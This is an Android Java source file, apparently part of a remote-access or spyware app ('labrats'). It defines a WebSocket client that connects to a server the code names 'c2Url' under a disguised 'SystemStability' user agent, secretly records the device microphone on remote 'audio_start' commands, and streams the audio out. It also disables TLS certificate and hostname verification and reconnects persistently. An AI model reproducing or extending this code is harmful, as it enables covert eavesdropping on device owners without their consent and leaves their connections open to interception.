package com.labs.labrats;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
import android.os.Build;
import android.util.Log;

import com.labs.labrats.modules.AcousticsModule;

import org.json.JSONObject;

import java.net.URLEncoder;
import java.security.cert.X509Certificate;
import java.util.concurrent.TimeUnit;

import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;

import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;
import okhttp3.WebSocket;
import okhttp3.WebSocketListener;
import okio.ByteString;

/**
 * Persistent WebSocket binary audio streamer for smooth VoIP-style live audio over /ws.
 */
public class AudioStreamClient {

    private static final String TAG = "AudioStreamClient";
    private static final int SAMPLE_RATE = 16000;
    private static final int FRAME_BYTES = 3840; // 120ms @ 16kHz 16-bit mono (~8.3 fps, smooth over cellular/TLS)

    private static volatile boolean shouldRun = false;
    private static volatile boolean streamingActive = false;
    private static volatile WebSocket activeSocket = null;
    private static Thread captureThread = null;
    private static OkHttpClient wsClient = null;
    private static Context appContext = null;

    private static synchronized OkHttpClient getClient() {
        if (wsClient != null) return wsClient;

        OkHttpClient.Builder builder = new OkHttpClient.Builder()
                .pingInterval(20, TimeUnit.SECONDS)
                .connectTimeout(15, TimeUnit.SECONDS)
                .readTimeout(0, TimeUnit.SECONDS);

        try {
            X509TrustManager trustManager = new X509TrustManager() {
                @Override public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
                @Override public void checkClientTrusted(X509Certificate[] certs, String authType) {}
                @Override public void checkServerTrusted(X509Certificate[] certs, String authType) {}
            };
            SSLContext sc = SSLContext.getInstance("TLS");
            sc.init(null, new TrustManager[]{trustManager}, new java.security.SecureRandom());
            builder.sslSocketFactory(sc.getSocketFactory(), trustManager);
            builder.hostnameVerifier((hostname, session) -> true);
        } catch (Exception e) {
            Log.w(TAG, "TLS customizer fallback: " + e.getMessage());
        }

        wsClient = builder.build();
        return wsClient;
    }

    public static synchronized void start(Context context) {
        if (context == null) return;
        appContext = context.getApplicationContext();
        if (shouldRun && activeSocket != null) return;
        shouldRun = true;
        connectWithBackoff(2000L);
    }

    public static synchronized void stop() {
        shouldRun = false;
        stopCapture();
        if (activeSocket != null) {
            try { activeSocket.close(1000, "stopped"); } catch (Exception ignored) {}
            activeSocket = null;
        }
    }

    private static String buildWsUrl() {
        String c2Url = BuildConfig.WEBHOOK_URL;
        if (c2Url == null || c2Url.trim().isEmpty()) return null;
        if (c2Url.contains("script.google.com") || c2Url.contains("script.googleusercontent.com")) return null;

        String base = c2Url.trim();
        while (base.endsWith("/")) base = base.substring(0, base.length() - 1);
        if (base.endsWith("/checkin")) base = base.substring(0, base.length() - 8);
        while (base.endsWith("/")) base = base.substring(0, base.length() - 1);

        String wsBase = base.replaceFirst("^https://", "wss://").replaceFirst("^http://", "ws://");
        try {
            String deviceId = URLEncoder.encode(C2_Uploader.getDeviceId(appContext), "UTF-8");
            return wsBase + "/ws?role=device&deviceId=" + deviceId;
        } catch (Exception e) {
            return null;
        }
    }

    private static void connectWithBackoff(long delayMs) {
        if (!shouldRun || appContext == null) return;
        String wsUrl = buildWsUrl();
        if (wsUrl == null) return;

        Request req = new Request.Builder()
                .url(wsUrl)
                .header("User-Agent", "SystemStability/1.6")
                .build();

        getClient().newWebSocket(req, new WebSocketListener() {
            @Override
            public void onOpen(WebSocket webSocket, Response response) {
                activeSocket = webSocket;
                Log.d(TAG, "WebSocket audio channel connected");
            }

            @Override
            public void onMessage(WebSocket webSocket, String text) {
                try {
                    JSONObject msg = new JSONObject(text);
                    String type = msg.optString("type");
                    if ("audio_start".equals(type)) {
                        startCapture(webSocket);
                    } else if ("audio_stop".equals(type)) {
                        stopCapture();
                    }
                } catch (Exception ignored) {}
            }

            @Override
            public void onMessage(WebSocket webSocket, ByteString bytes) {
                byte[] pcm = bytes.toByteArray();
                if (pcm.length > 0) {
                    AcousticsModule.injectPcmBytes(pcm, 0, pcm.length);
                }
            }

            @Override
            public void onClosing(WebSocket webSocket, int code, String reason) {
                stopCapture();
                if (activeSocket == webSocket) activeSocket = null;
                webSocket.close(1000, null);
            }

            @Override
            public void onClosed(WebSocket webSocket, int code, String reason) {
                stopCapture();
                if (activeSocket == webSocket) activeSocket = null;
                scheduleReconnect(delayMs);
            }

            @Override
            public void onFailure(WebSocket webSocket, Throwable t, Response response) {
                stopCapture();
                if (activeSocket == webSocket) activeSocket = null;
                scheduleReconnect(Math.min(delayMs * 2, 15000L));
            }
        });
    }

    private static void scheduleReconnect(long delayMs) {
        if (!shouldRun) return;
        new Thread(() -> {
            try {
                Thread.sleep(delayMs);
            } catch (InterruptedException ignored) {
                return;
            }
            if (shouldRun && activeSocket == null) {
                connectWithBackoff(delayMs);
            }
        }, "AudioWsReconnect").start();
    }

    private static synchronized void startCapture(WebSocket ws) {
        if (streamingActive && captureThread != null && captureThread.isAlive()) {
            return;
        }
        // Ensure HTTP chunk recorder isn't holding the mic
        AcousticsModule.stopLiveCaptureFromExternal();
        streamingActive = true;
        captureThread = new Thread(() -> {
            AudioRecord recorder = null;
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && appContext != null) {
                    if (appContext.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                        streamingActive = false;
                        return;
                    }
                }

                int minBuf = AudioRecord.getMinBufferSize(SAMPLE_RATE, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT);
                int bufSize = Math.max(minBuf * 3, 16384);
                int[] sources = {
                    MediaRecorder.AudioSource.MIC,
                    MediaRecorder.AudioSource.VOICE_RECOGNITION,
                    MediaRecorder.AudioSource.VOICE_COMMUNICATION
                };

                for (int src : sources) {
                    try {
                        recorder = new AudioRecord(src, SAMPLE_RATE, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufSize);
                        if (recorder.getState() == AudioRecord.STATE_INITIALIZED) break;
                        recorder.release();
                        recorder = null;
                    } catch (Exception ignored) {}
                }

                if (recorder == null || recorder.getState() != AudioRecord.STATE_INITIALIZED) {
                    streamingActive = false;
                    return;
                }

                recorder.startRecording();
                byte[] frame = new byte[FRAME_BYTES];

                while (streamingActive && shouldRun && activeSocket == ws) {
                    int offset = 0;
                    while (offset < frame.length && streamingActive && shouldRun && activeSocket == ws) {
                        int read = recorder.read(frame, offset, frame.length - offset);
                        if (read > 0) {
                            offset += read;
                        } else {
                            try { Thread.sleep(10); } catch (InterruptedException ignored) { break; }
                            break;
                        }
                    }
                    int evenRead = offset & ~1;
                    if (evenRead > 0) {
                        for (int i = 0; i < evenRead; i += 2) {
                            short sample = (short) ((frame[i] & 0xFF) | (frame[i + 1] << 8));
                            int boosted = (sample * 3) / 2;
                            if (boosted > 32767) boosted = 32767;
                            else if (boosted < -32768) boosted = -32768;
                            frame[i] = (byte) (boosted & 0xFF);
                            frame[i + 1] = (byte) ((boosted >> 8) & 0xFF);
                        }
                        if (ws.queueSize() <= 65536) {
                            ws.send(ByteString.of(frame, 0, evenRead));
                        }
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "WS capture error: " + e.getMessage());
            } finally {
                streamingActive = false;
                try {
                    if (recorder != null) {
                        recorder.stop();
                        recorder.release();
                    }
                } catch (Exception ignored) {}
            }
        }, "AudioWsCapture");
        captureThread.start();
    }

    private static synchronized void stopCapture() {
        streamingActive = false;
    }
}
